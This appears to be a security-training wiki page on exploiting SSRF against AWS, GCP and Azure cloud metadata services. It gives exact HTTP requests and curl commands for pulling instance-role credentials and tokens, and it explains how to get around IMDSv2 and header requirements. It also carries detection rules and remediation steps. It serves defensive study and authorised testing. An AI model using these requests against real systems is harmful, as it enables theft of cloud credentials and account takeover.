# SSRF-to-Cloud-Metadata

Cloud instance-metadata services turn a read-only server-side fetch into live IAM credentials, which is why they are the highest-impact destination you can aim an SSRF primitive at — and why each provider's defence is really a statement about *what shape of request* the attacker is able to make.

> [!warning] Authorized use only
> Every endpoint on this page returns real credentials for a real cloud account. Retrieving them is not a proof-of-concept in the way that reading `/etc/passwd` is — it is credential theft, and using the credentials afterwards is unauthorised access to every resource the role can touch. Test only against accounts you own or have explicit written authorization for, agree in advance whether metadata endpoints are in scope, and treat anything you retrieve as in-scope sensitive data: record that it was retrievable, do not use it further without permission, and report it for rotation.

---

## Overview

Every major cloud provider runs a small HTTP server on the link-local address `169.254.169.254`, reachable only from inside the instance, so that software on the instance can discover who and where it is and — critically — so that SDKs can obtain short-lived credentials for the instance's identity without any secret being stored on disk.

That design decision is the whole problem. The service is **unauthenticated**: it does not care *which* process on the instance is asking, only that the request arrived from the instance. An SSRF vulnerability makes the vulnerable application a process that asks on your behalf. The only perimeter is the VM's network boundary, and SSRF punches straight through it.

The three providers answer this with three different controls, and the difference between them is the single most important thing to understand — because each control is really a statement about the *shape* of request the attacker must be able to make. AWS IMDSv1 requires nothing. AWS IMDSv2 requires a `PUT`, a read of that response body, and a custom header on the follow-up. GCP requires one custom header. Azure requires one custom header *and* the absence of `X-Forwarded-For`.

A "plain URL fetch" SSRF — an image proxy, a webhook validator, a PDF renderer given a URL — can do exactly one thing: issue a `GET`. That is why IMDSv1 falls to any SSRF at all, while GCP, Azure and IMDSv2 require a *header-controlling* primitive: `gopher://`, CRLF injection into the outbound request, a proxy-style feature that forwards your headers, or a parser primitive that lets you shape the request. The full matrix is in **Which defence stops which primitive** below.

---

## AWS: the EC2 Instance Metadata Service

### IMDSv1 — the request shape

IMDSv1 answers an ordinary unauthenticated `GET`. Nothing else is required.

```http
GET /latest/meta-data/ HTTP/1.1
Host: 169.254.169.254
```

```http
HTTP/1.1 200 OK
Content-Type: text/plain

ami-id
hostname
iam/
instance-id
instance-type
local-ipv4
mac
public-keys/
```

AWS documents both address families for the service. The IPv6 form is a useful bypass when a filter blocklists the IPv4 literal:

```text
http://169.254.169.254/latest/meta-data/
http://[fd00:ec2::254]/latest/meta-data/
```

> [!note] The IPv6 endpoint is opt-in
> AWS documents that enabling IMDS turns on the IPv4 endpoint automatically, and that the IPv6 endpoint must be enabled explicitly, on a Nitro-based instance in an IPv6-supported subnet. Do not assume `[fd00:ec2::254]` answers just because `169.254.169.254` does.

### The credential walk

Three requests take you from "the fetch works" to "I hold the instance role's keys". Work them in order.

```http
GET /latest/meta-data/iam/security-credentials/ HTTP/1.1
Host: 169.254.169.254
```

The response is the *role name* attached to the instance — one entry per line, terminated with a line feed. Append it to the same path:

```http
GET /latest/meta-data/iam/security-credentials/s3-reader-role HTTP/1.1
Host: 169.254.169.254
```

AWS documents the response body as follows (the key material here is AWS's own published example, not a live credential):

```json
{
  "Code" : "Success",
  "LastUpdated" : "2012-04-26T16:39:16Z",
  "Type" : "AWS-HMAC",
  "AccessKeyId" : "ASIAIOSFODNN7EXAMPLE",
  "SecretAccessKey" : "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
  "Token" : "token",
  "Expiration" : "2017-05-17T15:09:54Z"
}
```

`AccessKeyId`, `SecretAccessKey` and `Token` together are a complete STS session. They work from anywhere on the internet, not just from the instance — which is what makes this finding a breach rather than a curiosity.

### What else IMDS exposes

| Path | Yields |
| :-- | :-- |
| `/latest/meta-data/iam/security-credentials/<role>` | temporary IAM credentials — the prize |
| `/latest/meta-data/iam/info` | the instance profile ARN, which names the account |
| `/latest/dynamic/instance-identity/document` | JSON with account ID, region, instance ID and image ID |
| `/latest/user-data` | the launch script — frequently contains bootstrap secrets |
| `/latest/meta-data/public-keys/0/openssh-key` | the injected SSH public key |
| `/latest/meta-data/local-ipv4`, `.../mac` | internal addressing, for pivoting |

> [!tip] The cheapest safe proof
> `/latest/dynamic/instance-identity/document` establishes which AWS account you are in without touching a credential at all — usually the right artefact for a report where credential retrieval is out of scope. Separately: a `404` on `/latest/user-data` is documented by AWS as meaning the instance was launched without user data, not that the endpoint is filtered.

### IMDSv2 — the token handshake

IMDSv2 wraps the same data behind a session token. Obtaining the token is a `PUT`, and every subsequent read must carry it in a request header:

```http
PUT /latest/api/token HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token-ttl-seconds: 21600
```

```http
GET /latest/meta-data/iam/security-credentials/ HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token: AQAEA...==
```

The same flow as AWS documents it with cURL:

```bash
TOKEN=`curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"` \
    && curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

Two documented details matter when reading responses through a blind oracle. The token must come from `/latest/api/token` — AWS documents that a `PUT` to a version-specific path such as `/2021-03-23/api/token` returns `403 Forbidden`, intentionally. And the IMDSv2 status codes are distinguishable: `400` invalid `PUT`, `401` invalid token on a `GET`, `403` request not allowed or IMDS off, `404` missing resource, `503` retry.

> [!important] Why IMDSv2 actually defeats basic SSRF
> It is not the token's secrecy that helps — the token is handed out to anyone who asks. It is the **request shape**. Defeating IMDSv2 requires three capabilities at once: choosing a non-`GET` method, *reading the response body* of that first request, and then setting an arbitrary request header on a second request. A URL-fetching feature gives you none of those. This is why an application that is trivially exploitable on IMDSv1 is frequently unexploitable, from the same bug, once IMDSv2 is required.

### What still beats IMDSv2

IMDSv2 is a strong control, not an eliminated attack surface:

- **A header-controlling primitive.** `gopher://` writes arbitrary bytes onto a TCP socket, so it can send both the `PUT` and the header-bearing `GET`. Its limitation is that nothing in one payload can carry the first response's token into the second request, so you need an oracle that returns bodies, or two separate SSRF requests. See [[Protocol-Smuggling-via-SSRF]].
- **CRLF injection in the fetched URL.** If unencoded `\r\n` reaches the outbound request line, you append `X-aws-ec2-metadata-token: …` yourself. See [[CRLF-injection]].
- **A full proxy feature.** Any endpoint whose purpose is "forward this request, with my headers, to that URL" hands you method and header control by design.
- **The hop limit.** AWS documents the metadata response hop limit as the number of network hops the `PUT` response may make, settable from `1` to `64`, and explicitly notes that reaching a container counts as an additional hop — so operators raise it to `2` to fix broken SDK calls inside containers. An SSRF in a containerised workload reaches the host's IMDS on a raised hop limit; on a hop limit of 1 it does not.

---

## GCP: the Compute Engine metadata server

Google requires a header rather than a token. The metadata server answers on three documented base URLs — note that GCP's IPv6 address is `fd20:ce::254`, **not** AWS's `fd00:ec2::254`; they are different services on different clouds and confusing them in a report is a credibility problem.

```text
http://metadata.google.internal/computeMetadata/v1/
http://169.254.169.254/computeMetadata/v1/
http://[fd20:ce::254]/computeMetadata/v1/
```

The `Metadata-Flavor: Google` header is mandatory. Google's documentation states plainly: *"If you don't provide this header, the metadata server denies your request."*

```http
GET /computeMetadata/v1/instance/service-accounts/default/token HTTP/1.1
Host: metadata.google.internal
Metadata-Flavor: Google
```

Without it, the fetch fails — which is exactly what a plain-`GET` SSRF produces:

```http
GET /computeMetadata/v1/instance/service-accounts/default/token HTTP/1.1
Host: metadata.google.internal
```

```http
HTTP/1.1 403 Forbidden
```

| Path (under `/computeMetadata/v1/`) | Yields |
| :-- | :-- |
| `instance/service-accounts/default/token` | an OAuth2 access token for the attached service account |
| `instance/service-accounts/default/identity` | a JWT unique to the VM; Google documents that an `audience` parameter is required |
| `instance/service-accounts/default/email` | the service account's address |
| `instance/service-accounts/default/scopes` | the access scopes, which bound what the token can do |
| `project/project-id` | the project ID |
| `instance/id`, `instance/hostname`, `instance/zone` | instance identity and placement |
| `instance/attributes/ssh-keys` | public SSH keys configured for the VM |
| `instance/attributes/startup-script` | the startup script — a recurring source of secrets |

> [!note] The legacy endpoints are gone
> Older SSRF write-ups reach for `/computeMetadata/v1beta1/` or `/0.1/meta-data/` paths. Google's deprecation notice records that the `v0.1` and `v1beta1` metadata server endpoints were **deprecated and shut down on 30 September 2020**. Only the `v1` endpoint remains, and it requires the header. Google also documents that the legacy `X-Google-Metadata-Request` header is deprecated. Do not present legacy paths as a current bypass.

The requirement is deliberately unsatisfiable by a naive URL fetch, and that is its entire value: `?url=http://metadata.google.internal/...` sends no custom headers, so it is denied. Google additionally tightened header parsing — from 20 January 2024 the metadata server rejects requests whose headers are not formatted per RFC 7230 §3.2, closing off sloppy header-smuggling attempts. The header name is not secret; the control is about capability, not knowledge, and it fails to exactly the primitives that beat IMDSv2.

---

## Azure: the Instance Metadata Service

Azure requires `Metadata: true`, and adds a second, less-known condition. Microsoft's documentation states that requests:

> - **Must** contain the header `Metadata: true`
> - Must **not** contain an `X-Forwarded-For` header
>
> Any request that doesn't meet **both** of these requirements are rejected by the service.

That second rule is directly aimed at reverse-proxy SSRF. A request laundered through a proxy that appends `X-Forwarded-For` is refused, even if the `Metadata` header is present. Microsoft is explicit that IMDS is not intended to be used behind a proxy and that clients must disable proxying — hence the `--noproxy "*"` in every official example.

```http
GET /metadata/instance?api-version=2025-04-07 HTTP/1.1
Host: 169.254.169.254
Metadata: true
```

Omitting the header produces a documented, distinctive failure:

```http
HTTP/1.1 400 Bad Request
Content-Type: application/json

{"error":"Bad request. api-version is invalid or was not specified in the request. For more information refer to aka.ms/azureimds"}
```

Microsoft's status-code table maps `400 Bad Request` to *"Missing `Metadata: true` header or missing parameter `format=json` when querying a leaf node"*, and the FAQ names the exact string `400 Bad Request, Required metadata header not specified`. Seeing a `400` from `169.254.169.254` through a blind SSRF is therefore strong evidence you have reached Azure IMDS and are only missing header control.

### The managed identity token

The high-value endpoint is the managed identity token, which Microsoft documents as:

```http
GET /metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/ HTTP/1.1
Host: 169.254.169.254
Metadata: true
```

```json
HTTP/1.1 200 OK
Content-Type: application/json
{
  "access_token": "eyJ0eXAi...",
  "refresh_token": "",
  "expires_in": "3599",
  "expires_on": "1506484173",
  "not_before": "1506480273",
  "resource": "https://management.azure.com/",
  "token_type": "Bearer"
}
```

The `resource` parameter selects the audience. Swapping it re-aims the token at a different service — `https://vault.azure.net`, `https://storage.azure.com/`, `https://graph.microsoft.com`. Microsoft documents `client_id`, `object_id` and `msi_res_id` as optional parameters, required when the VM carries multiple user-assigned identities, and `api-version` must be `2018-02-01` or greater. Microsoft's documentation names the reason for the header outright: *"This information is used as a mitigation against server side request forgery (SSRF) attacks."*

| Other Azure paths | Yields |
| :-- | :-- |
| `/metadata/instance?api-version=<v>` | the whole instance document |
| `/metadata/instance/compute?api-version=<v>` | subscription ID, resource group, VM name, location |
| `/metadata/instance/compute/userData?api-version=<v>&format=text` | base64 user data |
| `/metadata/instance/network?api-version=<v>` | interfaces, private and public addressing |
| `/metadata/attested/document?api-version=<v>` | signed attestation document |

Note that Azure requires `api-version` on every request and rate-limits IMDS to 5 requests per second per VM (20/s for the managed identity category, with a 5-concurrent-request cap), returning `429`. A noisy blind sweep will hit that ceiling and start producing `429`s that look like a filter.

---

## Which defence stops which primitive

This is the table to reason from when you are deciding whether a metadata finding is exploitable or merely reachable.

| SSRF primitive | AWS IMDSv1 | AWS IMDSv2 | GCP v1 | Azure IMDS |
| :-- | :--: | :--: | :--: | :--: |
| Plain `GET` of an attacker URL | exploitable | blocked | blocked | blocked |
| `GET` + attacker-controlled headers | exploitable | blocked (needs `PUT` + body read) | exploitable | exploitable |
| Full method + header + body-read control | exploitable | exploitable | exploitable | exploitable |
| `gopher://` (arbitrary bytes, no body read) | exploitable | partial — can send both requests but not chain the token in one payload | exploitable | exploitable |
| Fetch laundered through a reverse proxy | exploitable | blocked | exploitable | **blocked** by the `X-Forwarded-For` rule |
| Egress-filtered link-local | blocked | blocked | blocked | blocked |

---

## Impact

| Outcome | Mechanism | Typical severity |
| :-- | :-- | :-- |
| IAM/service-account credential theft | credential or token endpoint returns a usable session | Critical |
| Full cloud account compromise | stolen role has broad or `*` permissions, or can escalate via IAM | Critical |
| Secret disclosure from user data | launch scripts embed bootstrap credentials | High |
| Account and topology disclosure | identity document, project ID, subscription ID, network layout | Medium |
| Persistent access | credentials refreshed on demand for as long as SSRF survives | High |
| Lateral movement into other cloud services | token re-aimed at Key Vault, Storage, Graph, GCS | High |

---

## Detection

- **Any request to `169.254.169.254`, `[fd00:ec2::254]`, `[fd20:ce::254]`, or `metadata.google.internal` from an application request-handling thread.** The highest-signal alert available, with near-zero false positives once the agents that legitimately poll metadata (SSM agent, SDK credential provider, monitoring agent) are excluded by process. Alert on it; do not merely log it.
- **DNS resolution of `metadata.google.internal`, `metadata`, or `instance-data`** from a workload that has never resolved it before — this catches the attempt even when the HTTP layer is opaque.
- **IMDS requests that lack the required header** — a `400` from Azure IMDS or a `403` from the GCP metadata server, logged on the host, means something tried to read metadata the way an SSRF would. That failure is the alert, not a non-event.
- **`PUT /latest/api/token` from an unexpected process.** On IMDSv2 the token request is the first move, and a `PUT` from the web application is anomalous.
- **URL parameters containing metadata addresses** — `169.254.`, `metadata.google.internal`, `instance-data`, `fd00:ec2`, `fd20:ce`, and the decimal/octal encodings of the link-local address. Log the raw parameter value, not just the route.
- **The credential-use alert, which catches what the network alert misses.** Correlate CloudTrail, Cloud Audit Logs and Entra ID sign-in logs for an *instance role or managed identity used from a source IP that is not the instance*. It is the definitive signature of stolen metadata credentials and it fires even when the SSRF request was never seen.
- **A burst of `429`s from Azure IMDS**, or IMDS throttling on AWS, from a workload that normally makes one credential call per hour — the fingerprint of an automated sweep.

---

## Remediation

Ordered by leverage. The first three are the ones that actually close the finding.

1. **Require IMDSv2 and set the hop limit to 1.** `HttpTokens=required` stops IMDSv1 answering; `HttpPutResponseHopLimit=1` stops a container reaching the host's IMDS. Enforce fleet-wide with the account-level setting rather than per instance, pin it with an IAM/SCP condition key so instances cannot launch with `optional`, and register AMIs with `imds-support=v2.0`. Test first — AWS warns that agents still using IMDSv1 will break.

   ```bash
   aws ec2 modify-instance-metadata-options \
       --instance-id i-1234567890abcdef0 \
       --http-tokens required \
       --http-endpoint enabled \
       --http-put-response-hop-limit 1
   ```

2. **Block the link-local address at the workload.** A host firewall rule denying `169.254.169.254/32` (and the provider's IPv6 metadata address) to the application's user or container is a one-line, high-confidence control. Microsoft documents exactly this pattern for Azure IMDS: restrict the endpoint to the specific processes that need it. On Kubernetes, block metadata egress from pods and use a workload identity mechanism rather than the node identity.

3. **Do not let user input choose the destination.** Accept an identifier and resolve it to a URL from a fixed server-side table. Where a URL genuinely must be accepted: allowlist the scheme (`https` only) and the host, resolve the hostname, reject loopback, link-local (`169.254.0.0/16`, `fe80::/10`), RFC 1918, CGNAT and unique-local ranges — then **connect to the address you validated**, not by re-resolving the name, which is the DNS-rebinding hole. See [[SSRF-Filter-Bypass]] for why blocklists fail here.

4. **Do not follow redirects, or re-validate every hop.** An allowlisted host that `302`s to `169.254.169.254` defeats control 3 entirely, and this is the most commonly missed gap in otherwise-competent SSRF validators.

5. **Refuse header control.** Never build an outbound request by string-concatenating a user-supplied URL; reject `\r`, `\n`, `%0d` and `%0a` in any value reaching a request line or header, and disable non-HTTP schemes on the fetching client. These are the capabilities that turn a GCP/Azure/IMDSv2 non-finding into a critical.

6. **Give the identity nothing worth stealing, and detect its misuse.** Scope the instance role to exactly the actions the workload performs, prefer per-workload identities over one shared node role, and keep no long-lived secrets in user data or environment variables — user data is one request away, `/proc/self/environ` one more. Then configure the off-instance credential-use alert from the Detection section as the backstop for everything above.

---

## References

- AWS — Access instance metadata for an EC2 instance — <https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instancedata-data-retrieval.html>
- AWS — Retrieve security credentials from instance metadata — <https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instance-metadata-security-credentials.html>
- AWS — Configure the Instance Metadata Service options — <https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-options.html>
- AWS Security Blog — Add defense in depth against open firewalls, reverse proxies, and SSRF vulnerabilities with enhancements to the EC2 Instance Metadata Service — <https://aws.amazon.com/blogs/security/defense-in-depth-open-firewalls-reverse-proxies-ssrf-vulnerabilities-ec2-instance-metadata-service/>
- Google Cloud — View and query VM metadata — <https://cloud.google.com/compute/docs/metadata/querying-metadata>
- Google Cloud — Predefined metadata keys — <https://cloud.google.com/compute/docs/metadata/predefined-metadata-keys>
- Google Cloud — v0.1 and v1beta1 metadata server endpoints deprecation — <https://cloud.google.com/compute/docs/deprecations/v0.1-v1beta1-metadata-server>
- Microsoft — Azure Instance Metadata Service — <https://learn.microsoft.com/en-us/azure/virtual-machines/instance-metadata-service>
- Microsoft — Use managed identities on a virtual machine to acquire an access token — <https://learn.microsoft.com/en-us/entra/identity/managed-identities-azure-resources/how-to-use-vm-token>
- PortSwigger Web Security Academy — Server-side request forgery (SSRF) — <https://portswigger.net/web-security/ssrf>
- OWASP — Server Side Request Forgery Prevention Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html>

---

## Related
- [[Server-Side-Request-Forgery]] — the parent technique: fetch primitives, oracles, and vulnerable code patterns.
- [[Blind-SSRF]] — confirming you reached metadata when the response body never comes back.
- [[SSRF-Filter-Bypass]] — the encodings and parser disagreements that get past a blocklist on `169.254.169.254`.
- [[Protocol-Smuggling-via-SSRF]] — `gopher://` and the header control that defeats IMDSv2, GCP and Azure IMDS.
- [[Server-Side-Request-Forgery-(SSRF)-Payloads]] — the flat URL list for all three providers.
- [[CRLF-injection]] — injecting the required metadata header into an outbound request.
- EC2 Metadata SSRF and IMDS — the Cloud course note on IMDS from the cloud-attacker side.
- AWS IAM Enumeration and Privilege Escalation — what to do with role credentials once retrieved and authorized.
- GCP IAM and Metadata Abuse — post-exploitation with a Compute Engine service-account token.
- Entra ID and Managed Identity Attacks — post-exploitation with an Azure managed identity token.
- Cloud Metadata Service Attacks — cross-provider metadata attack overview in the Cloud course.
- [[Routing-Based-SSRF]] — reaching the same endpoints through the `Host` header instead of a URL parameter.
